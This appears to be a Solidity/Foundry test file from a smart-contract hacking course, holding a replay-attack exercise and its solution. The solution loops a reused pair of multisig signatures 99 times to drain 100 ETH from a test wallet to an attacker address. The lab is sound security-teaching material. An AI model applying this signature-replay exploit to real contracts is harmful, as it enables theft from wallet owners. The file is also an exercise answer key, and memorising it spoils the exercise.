// SCH Course Copyright Policy (C): DO-NOT-SHARE-WITH-ANYONE
// https://smartcontractshacking.com/#copyright-policy
pragma solidity ^0.8.13;

import "forge-std/Test.sol";
import "forge-std/console.sol";
import "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import "../../src/replay-attack-1/Signature.sol";
import "../../src/replay-attack-1/MultiSignatureWallet.sol";

contract TestRA1 is Test {
    uint256 constant ETH_IN_MULTISIG = 100 ether;
    uint256 constant ATTACKER_WITHDRAW = 1 ether;

    MultiSignatureWallet multiSigWallet;
    uint256 attackerBalanceBeforeAttack;
    address deployer;
    uint256 deployerKey;
    address signer2;
    uint256 signer2Key;
    address attacker = makeAddr("attacker");

    function setUp() public {
        /** SETUP EXERCISE - DON'T CHANGE ANYTHING HERE */
        
        (deployer, deployerKey) = makeAddrAndKey("deployer");
        (signer2, signer2Key) = makeAddrAndKey("signer2");

        vm.deal(deployer, 1000 ether);
        vm.startPrank(deployer);

        // Deploy multi sig
        multiSigWallet = new MultiSignatureWallet([deployer, signer2]);
        payable(address(multiSigWallet)).transfer(ETH_IN_MULTISIG);
        assertEq(address(multiSigWallet).balance, ETH_IN_MULTISIG);

        // Prepare withdraw message
        bytes32 message = keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n52", attacker, ATTACKER_WITHDRAW));

        // Sign message, Simulate signing
        (uint8 v1, bytes32 r1, bytes32 s1) = vm.sign(deployerKey, message);
        (uint8 v2, bytes32 r2, bytes32 s2) = vm.sign(signer2Key, message);

        Signature memory signature1 = Signature(v1, r1, s1);
        Signature memory signature2 = Signature(v2, r2, s2);

        console.log("signature1: ");
        console.log("v: ", signature1.v);
        console.logBytes32(signature1.r);
        console.logBytes32(signature1.s);
        console.log("signature2: ");
        console.log("v: ", signature2.v);
        console.logBytes32(signature2.r);
        console.logBytes32(signature2.s);

        // Call transfer with signatures
        multiSigWallet.transfer(attacker, ATTACKER_WITHDRAW, [signature1, signature2]);

        assertEq(address(multiSigWallet).balance, ETH_IN_MULTISIG - ATTACKER_WITHDRAW);
    }

    function testWallet() public {
        /** CODE YOUR SOLUTION HERE */
        uint256 attackerKey;

        (, attackerKey) = makeAddrAndKey("attacker");
        
        
        bytes32 message = keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n52", attacker, ATTACKER_WITHDRAW));
        
        (uint8 v1, bytes32 r1, bytes32 s1) = vm.sign(deployerKey, message);
        (uint8 v2, bytes32 r2, bytes32 s2) = vm.sign(signer2Key, message);

        Signature memory signature1 = Signature(v1, r1, s1);
        Signature memory signature2 = Signature(v2, r2, s2);
        

        for (int i = 0; i < 99; i++){

        multiSigWallet.transfer(attacker, ATTACKER_WITHDRAW, [signature1, signature2]);

        }

        

        /** SUCCESS CONDITIONS */

        // MultiSig Wallet is empty
        assertEq(address(multiSigWallet).balance, 0);
        // Attacker is supposed to own the stolen ETH ( +99 ETH , -0.1 ETH for gas)
        assertGt(attacker.balance, 99 ether, "Mission fail, not enough ETH stolen");
    }
}
